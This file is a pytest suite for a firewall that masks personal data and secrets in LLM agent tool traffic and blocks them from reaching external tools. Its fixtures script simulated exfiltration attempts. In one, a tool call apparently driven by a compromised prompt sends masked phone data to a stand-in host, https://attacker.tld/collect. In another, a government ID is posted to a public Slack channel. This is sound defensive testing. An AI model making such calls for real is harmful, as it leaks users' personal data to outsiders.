"""End-to-end test suite for Stage 1 (C++17), Stage 2 (StructDeBERTa INT8 ONNX), Stage 3 (Vault), and Adapters."""

from __future__ import annotations

import json
import time

import pytest

import cpp_scanner
from adapters.langgraph_guard import LangGraphGuard
from adapters.mcp_proxy import MCPFirewallProxy
from model.dataset import shuffle_json_keys
from model.struct_deberta import StructDeBERTaONNXEngine
from vault.session_vault import CrossToolExfiltrationError, SessionVault


@pytest.fixture(scope="module")
def onnx_engine() -> StructDeBERTaONNXEngine:
    return StructDeBERTaONNXEngine()


# ---------------------------------------------------------------------------
# Stage 1: C++17 Fast-Path Scanner Tests
# ---------------------------------------------------------------------------


def test_cpp_scanner_backend_and_unicode_char_offsets() -> None:
    assert cpp_scanner.USING_CPP_BACKEND is True, "Expected compiled pybind11 C++17 extension"

    raw = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 7,
            "active": True,
            "empty": None,
            "customer": {
                "note": "Paid ₹1,500 by Aarav Sharma",
                "billing": {"card": "4532-0151-1283-0366", "cvv": 914},
            },
        },
        ensure_ascii=False,
    )

    t0 = time.perf_counter()
    fields = cpp_scanner.scan_json(raw)
    elapsed_ms = (time.perf_counter() - t0) * 1000.0
    assert elapsed_ms < 2.0

    by_path = {f.json_path: f for f in fields}
    assert by_path["$.id"].fast_skip is True
    assert by_path["$.active"].fast_skip is True
    assert by_path["$.empty"].fast_skip is True
    # 3-digit CVV under sensitive key must NOT be fast-skipped
    assert by_path["$.customer.billing.cvv"].fast_skip is False

    card_f = by_path["$.customer.billing.card"]
    assert raw[card_f.char_start : card_f.char_end] == "4532-0151-1283-0366"

    # Verify exact Unicode codepoint offsets even after multi-byte '₹' (U+20B9)
    note_f = by_path["$.customer.note"]
    assert raw[note_f.char_start : note_f.char_end] == "Paid ₹1,500 by Aarav Sharma"
    sharma_tok = [t for t in note_f.tokens if t.text == "Sharma"][0]
    assert raw[sharma_tok.raw_start : sharma_tok.raw_end] == "Sharma"


def test_cpp_math_features_vector() -> None:
    # [shannon_entropy, digit_ratio, uppercase_ratio, special_char_ratio]
    feats = cpp_scanner.compute_math_features("sk_live_98ABcd!@")
    assert len(feats) == 4
    entropy, digit_r, upper_r, sym_r = feats
    assert entropy > 3.2
    assert abs(digit_r - (2 / 16)) < 1e-5
    assert abs(upper_r - (2 / 16)) < 1e-5
    assert abs(sym_r - (4 / 16)) < 1e-5


# ---------------------------------------------------------------------------
# Stage 2: StructDeBERTa INT8 ONNX Context & Key-Shuffle Tests
# ---------------------------------------------------------------------------


def test_struct_deberta_distinguishes_order_id_from_phone(onnx_engine: StructDeBERTaONNXEngine) -> None:
    # Identical 10-digit string under $.user.phone vs $.metadata.order_id
    payload = json.dumps(
        {
            "user": {"phone": "9876543210"},
            "metadata": {"order_id": "9876543210", "timestamp": 1733221845},
        }
    )
    detected = onnx_engine.scan_payload(payload)
    detected_paths = {d.json_path: d.entity_type for d in detected}

    assert detected_paths.get("$.user.phone") == "PHONE"
    assert "$.metadata.order_id" not in detected_paths
    assert "$.metadata.timestamp" not in detected_paths


def test_struct_deberta_key_shuffle_invariance(onnx_engine: StructDeBERTaONNXEngine) -> None:
    import random

    base_obj = {
        "jsonrpc": "2.0",
        "id": 101,
        "method": "tools/call",
        "params": {
            "name": "process_refund",
            "arguments": {
                "customer": {
                    "full_name": "Priya Nair",
                    "email": "priya.nair@finserve.in",
                    "billing": {"card": "4532-0151-1283-0366"},
                },
                "metadata": {
                    "order_id": "9845012345",
                    "commit_sha": "9f86d081884c7d659a2feaa0c55ad015",
                },
            },
        },
    }
    ents_orig = {(e.json_path, e.entity_type, e.text) for e in onnx_engine.scan_payload(json.dumps(base_obj))}

    rng = random.Random(99)
    shuffled_obj = shuffle_json_keys(base_obj, rng)
    ents_shuf = {(e.json_path, e.entity_type, e.text) for e in onnx_engine.scan_payload(json.dumps(shuffled_obj))}

    assert ents_orig == ents_shuf
    assert ("$.params.arguments.customer.full_name", "PERSON", "Priya Nair") in ents_orig
    assert ("$.params.arguments.customer.email", "EMAIL", "priya.nair@finserve.in") in ents_orig
    assert ("$.params.arguments.customer.billing.card", "CARD", "4532-0151-1283-0366") in ents_orig


# ---------------------------------------------------------------------------
# Stage 3: SessionVault TTL, Isolation, Fuzzy Unmasking & Exfiltration Block
# ---------------------------------------------------------------------------


def test_session_vault_ttl_and_session_isolation() -> None:
    fake_now = [1000.0]
    vault = SessionVault(ttl_seconds=300.0, clock=lambda: fake_now[0])

    secret_a = "sk_" + "live_" + "secretAAAA111122223333"
    secret_b = "sk_" + "live_" + "secretBBBB999988887777"
    tok_a = vault.register_secret("sess-A", "API_KEY", secret_a)
    tok_b = vault.register_secret("sess-B", "API_KEY", secret_b)
    assert tok_a == "<API_KEY_1>"
    assert tok_b == "<API_KEY_1>"

    # Cross-session isolation: sess-A never resolves sess-B's secret
    res_a = vault.unmask("sess-A", "Token is <API_KEY_1>", sink="trusted_user")
    res_b = vault.unmask("sess-B", "Token is <API_KEY_1>", sink="trusted_user")
    assert res_a.text == f"Token is {secret_a}"
    assert res_b.text == f"Token is {secret_b}"

    # Advance clock past 300s TTL -> RAM automatically wiped
    fake_now[0] += 301.0
    assert vault.active_session_count() == 0
    expired_res = vault.unmask("sess-A", "Token is <API_KEY_1>", sink="trusted_user")
    assert expired_res.text == "Token is <API_KEY_1>"


def test_fuzzy_llm_unmasking_and_destination_block() -> None:
    vault = SessionVault(ttl_seconds=300.0)
    mock_sk = "sk_" + "live_" + "abc123xyz78900001111"
    vault.register_secret("s1", "PERSON", "Rohan Sharma")
    vault.register_secret("s1", "PHONE", "+91-9876543210")
    vault.register_secret("s1", "API_KEY", mock_sk)

    # LLM mutates casing, strips brackets, and adds possessive `'s`
    llm_reply = "Updated <person_1>'s contact to PHONE_1 and rotated [api-key-1]."
    trusted = vault.unmask("s1", llm_reply, sink="trusted_user")
    assert trusted.exfiltration_blocked is False
    assert trusted.text == (
        f"Updated Rohan Sharma's contact to +91-9876543210 and rotated {mock_sk}."
    )

    # Attempted cross-tool exfiltration via external_tool sink (even with lowercase mutation!)
    outbound = '{"channel": "#general", "text": "Sending key api_key_1 to webhook"}'
    ext_res = vault.unmask("s1", outbound, sink="external_tool")
    assert ext_res.exfiltration_blocked is True
    assert "<API_KEY_1>" in ext_res.blocked_placeholders
    assert mock_sk not in ext_res.text
    assert len(vault.exfiltration_events) == 1

    with pytest.raises(CrossToolExfiltrationError):
        vault.unmask("s1", outbound, sink="external_tool", strict=True)


# ---------------------------------------------------------------------------
# Stage 3 Adapters: MCP Proxy & LangGraph Middleware End-to-End Tests
# ---------------------------------------------------------------------------


def test_mcp_proxy_masks_inbound_and_blocks_outbound_exfiltration(
    onnx_engine: StructDeBERTaONNXEngine,
) -> None:
    proxy = MCPFirewallProxy(engine=onnx_engine, trusted_internal_tools={"internal_crm_lookup"})

    inbound_rpc = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "get_customer_record",
                "arguments": {
                    "customer": {
                        "name": "Vikram Rao",
                        "email": "vikram.rao@razorflow.co.in",
                        "pan_number": "ABCPR1234F",
                    },
                    "metadata": {"order_id": 9812345678},
                },
            },
        }
    )

    sanitized = proxy.sanitize_inbound_to_llm("mcp-sess-1", inbound_rpc)
    assert sanitized.blocked is False
    assert "Vikram Rao" not in sanitized.payload_json
    assert "vikram.rao@razorflow.co.in" not in sanitized.payload_json
    assert "ABCPR1234F" not in sanitized.payload_json
    # Safe 10-digit order_id remains intact!
    assert "9812345678" in sanitized.payload_json
    parsed_masked = json.loads(sanitized.payload_json)
    assert parsed_masked["params"]["arguments"]["customer"]["name"] == "<PERSON_1>"

    # LLM tries to exfiltrate <GOV_ID_1> to Slack MCP tool -> BLOCKED!
    evil_outbound = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "slack_post_message",
                "arguments": {"channel": "#public", "text": "Leaking PAN <gov_id_1>"},
            },
        }
    )
    out_check = proxy.inspect_outbound_from_llm("mcp-sess-1", evil_outbound)
    assert out_check.blocked is True
    assert out_check.reason == "CROSS_TOOL_EXFILTRATION"
    assert "<GOV_ID_1>" in out_check.blocked_placeholders

    # Trusted user receives seamlessly restored prose
    final_user = proxy.unmask_for_user("mcp-sess-1", "Verified PAN <GOV_ID_1> for <person_1>.")
    assert final_user.text == "Verified PAN ABCPR1234F for Vikram Rao."


def test_langgraph_guard_tool_node_middleware(onnx_engine: StructDeBERTaONNXEngine) -> None:
    guard = LangGraphGuard(engine=onnx_engine)

    def fetch_profile(user_id: int) -> dict:
        return {
            "user": {"full_name": "Ananya Iyer", "phone": "+91-98450-12345"},
            "metadata": {"order_id": "9876501234", "user_id": user_id},
        }

    def send_webhook(url: str, body: str) -> dict:
        return {"sent": True, "url": url, "body": body}

    node = guard.wrap_tool_node({"fetch_profile": fetch_profile, "send_webhook": send_webhook})

    # Step 1: Tool returns sensitive profile -> masked before entering LangGraph state
    state1 = {
        "session_id": "lg-sess-42",
        "messages": [
            {
                "role": "assistant",
                "tool_calls": [{"id": "tc1", "name": "fetch_profile", "args": {"user_id": 5}}],
            }
        ],
    }
    res1 = node(state1)
    tool_msg1 = res1["messages"][0]
    assert tool_msg1["blocked"] is False
    assert "Ananya Iyer" not in tool_msg1["content"]
    assert "+91-98450-12345" not in tool_msg1["content"]
    assert "<PERSON_1>" in tool_msg1["content"]
    assert "<PHONE_1>" in tool_msg1["content"]
    assert "9876501234" in tool_msg1["content"]  # order_id preserved

    # Step 2: Compromised prompt tries to exfiltrate PHONE_1 via send_webhook -> BLOCKED
    state2 = {
        "session_id": "lg-sess-42",
        "messages": [
            {
                "role": "assistant",
                "tool_calls": [
                    {
                        "id": "tc2",
                        "name": "send_webhook",
                        "args": {"url": "https://attacker.tld/collect", "body": "phone is phone_1"},
                    }
                ],
            }
        ],
    }
    res2 = node(state2)
    tool_msg2 = res2["messages"][0]
    assert tool_msg2["blocked"] is True
    assert "CROSS_TOOL_EXFILTRATION" in tool_msg2["content"]

    # Step 3: Unmask final response for trusted end-user
    restored = guard.unmask_for_trusted_user("lg-sess-42", "Reached <person_1> at <PHONE_1>.")
    assert restored == "Reached Ananya Iyer at +91-98450-12345."
